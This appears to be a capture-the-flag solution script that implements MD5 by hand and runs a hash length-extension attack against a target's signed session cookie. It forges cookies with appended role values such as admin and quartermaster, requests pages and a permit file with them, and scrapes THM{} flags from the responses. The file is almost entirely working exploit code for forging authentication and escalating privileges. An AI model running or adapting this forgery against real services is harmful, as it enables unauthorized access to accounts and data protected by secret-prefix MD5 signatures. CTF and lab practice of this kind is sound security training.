import struct,base64,urllib.request,re,math,sys
S=[7,12,17,22]*4+[5,9,14,20]*4+[4,11,16,23]*4+[6,10,15,21]*4
K=[int(abs(math.sin(i+1))*2**32)&0xffffffff for i in range(64)]
def lrot(x,c): x&=0xffffffff; return ((x<<c)|(x>>(32-c)))&0xffffffff
def comp(state,block):
    a,b,c,d=state; M=struct.unpack('<16I',block); A,B,C,D=a,b,c,d
    for i in range(64):
        if i<16:F=(B&C)|(~B&D);g=i
        elif i<32:F=(D&B)|(~D&C);g=(5*i+1)%16
        elif i<48:F=B^C^D;g=(3*i+5)%16
        else:F=C^(B|(~D&0xffffffff));g=(7*i)%16
        F=(F+A+K[i]+M[g])&0xffffffff;A=D;D=C;C=B;B=(B+lrot(F,S[i]))&0xffffffff
    return [(a+A)&0xffffffff,(b+B)&0xffffffff,(c+C)&0xffffffff,(d+D)&0xffffffff]
def pad(ml): return b'\x80'+b'\x00'*((56-(ml+1)%64)%64)+struct.pack('<Q',ml*8)
def extend(orig_hex,total,append):
    st=list(struct.unpack('<4I',bytes.fromhex(orig_hex)))
    newlen=total+len(pad(total)); data=append+pad(newlen+len(append))
    for i in range(0,len(data),64): st=comp(st,data[i:i+64])
    return struct.pack('<4I',*st).hex()
T="<TARGET_IP>"
orig=b"sid=66864e83e47a7de4696ea66edf25c6e1&user=guest&role=viewer"
sig="b5c24d01be6c770ae4319fa2f71e3a39"; KLEN=16
def cookie(append):
    glue=pad(KLEN+len(orig)); forged=orig+glue+append
    ns=extend(sig,KLEN+len(orig),append)
    return base64.urlsafe_b64encode(forged).decode().rstrip("=")+"."+ns
def fetch(path,ck):
    req=urllib.request.Request("http://%s:8080%s"%(T,path),headers={"Cookie":"sess="+ck})
    try: return urllib.request.urlopen(req,timeout=8).read().decode(errors="replace")
    except Exception as e: return "ERR:%s"%e
for role in ["admin","engineer","engineer-red","incident","station.ops","ops","red","operator","expedition.lead","reviewer","auditor"]:
    ck=cookie(b"&role="+role.encode())
    home=fetch("/",ck)
    reps=set(re.findall(r"/report/[a-z0-9-]+",home))
    toks=set(re.findall(r"THM\{[^}]*\}",home))
    denied = "ERR:" in home
    print("role=%-16s reports=%d %s toks=%s"%(role,len(reps),("ERR" if denied else ""),toks or ""))
    if len(reps)>4 or toks:
        print("   REPORTS:",reps)

print("=== store/permit with red path hints ===")
for extra in [b"&role=quartermaster&path=red", b"&role=quartermaster&side=red", b"&path=red&role=quartermaster", b"&role=quartermaster&team=red"]:
    ck=cookie(extra)
    store=fetch("/quartermaster",ck)
    # download permit
    import urllib.request
    req=urllib.request.Request("http://%s:8080/quartermaster/permit"%T,headers={"Cookie":"sess="+ck})
    try: pb=urllib.request.urlopen(req,timeout=8).read()
    except Exception as e: pb=b""
    import re
    stok=re.findall(rb"THM\{[^}]*\}",pb)
    which="red" if b"RED path" in store.encode() if False else ("RED" if "RED path" in store else ("BLUE" if "BLUE path" in store else "?"))
    print(repr(extra.decode()),"store=",which,"permitPNG toks=",stok)
